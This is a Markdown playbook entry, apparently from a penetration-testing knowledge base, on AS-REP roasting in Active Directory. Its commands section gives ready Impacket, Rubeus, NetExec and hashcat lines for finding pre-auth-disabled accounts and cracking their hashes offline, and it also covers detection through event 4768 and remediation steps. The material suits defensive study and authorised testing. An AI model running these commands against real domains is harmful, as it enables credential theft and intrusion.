---
id: AD-ASREP-ROASTING
title: "AS-REP Roasting"
category: active-directory
attack: ["T1558.004"]
platforms: ["windows", "linux", "ad"]
tags: ["kerberos", "asrep", "preauth", "hashcat"]
tools: ["impacket", "rubeus", "hashcat"]
risk: medium
---
# AS-REP Roasting

> **ATT&CK:** T1558.004 · **Category:** Active Directory · **Platforms:** windows, linux, ad · **OPSEC risk:** medium

## Overview

Accounts configured with 'Do not require Kerberos pre-authentication' (UF_DONT_REQUIRE_PREAUTH) will return an AS-REP whose encrypted portion is derived from the user's password, with no credentials needed from the requester. An attacker (even unauthenticated, if a valid username is known) requests the AS-REP and cracks it offline to recover the password. It is used early for initial access or lateral movement when pre-auth-disabled accounts exist.

## Commands

```bash
# Impacket: spray a username list unauthenticated to find pre-auth-disabled accounts.
GetNPUsers.py <DOMAIN>/ -usersfile <USERS.txt> -no-pass -dc-ip <DC_IP> -format hashcat -outputfile asrep.txt
# Authenticated: query LDAP for DONT_REQ_PREAUTH accounts and roast them.
GetNPUsers.py <DOMAIN>/<USER>:'<PASSWORD>' -request -dc-ip <DC_IP> -format hashcat -outputfile asrep.txt
# Windows in-memory AS-REP roast of all vulnerable accounts in the domain.
Rubeus.exe asreproast /format:hashcat /outfile:asrep.txt /nowrap
# Enumerate and roast pre-auth-disabled accounts via NetExec.
netexec ldap <DC_IP> -u <USER> -p '<PASSWORD>' --asreproast asrep.txt
# Offline crack of $krb5asrep$23$ (RC4) hashes.
hashcat -m 18200 -a 0 asrep.txt <WORDLIST> -r rules/best64.rule
```

## Detection & OPSEC

AS-REQ/AS-REP requests generate DC event 4768 (Kerberos TGT requested). A roast shows 4768 with Pre-Authentication Type 0 and typically Ticket Encryption Type 0x17 (RC4). Unauthenticated username spraying (GetNPUsers against a user list) produces many 4768 events, including failures with result code 0x6 (KDC_ERR_C_PRINCIPAL_UNKNOWN) for invalid usernames from a single source, which looks like enumeration. A legitimate pre-auth-disabled logon is rare, so 4768 with pre-auth type 0 is itself a strong indicator. Cracking is offline. Planting a decoy account with pre-auth disabled and a long password surfaces attackers cheaply.

## Remediation

Audit for and remove the 'Do not require Kerberos pre-authentication' flag on all accounts (Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true}); only leave it where a documented legacy requirement exists, and then enforce a very long random password and AES-only encryption. Alert on event 4768 with pre-authentication type 0 and on RC4 AS-REPs. Deploy an AS-REP-roast honeytoken account and flag any 4768 against it. Enforce strong password policy / fine-grained password policies so any recovered hash resists offline cracking.

## References

- https://attack.mitre.org/techniques/T1558/004/
- https://www.thehacker.recipes/ad/movement/kerberos/asreproast
- https://book.hacktricks.xyz/windows-hardening/active-directory-methodology/asreproast

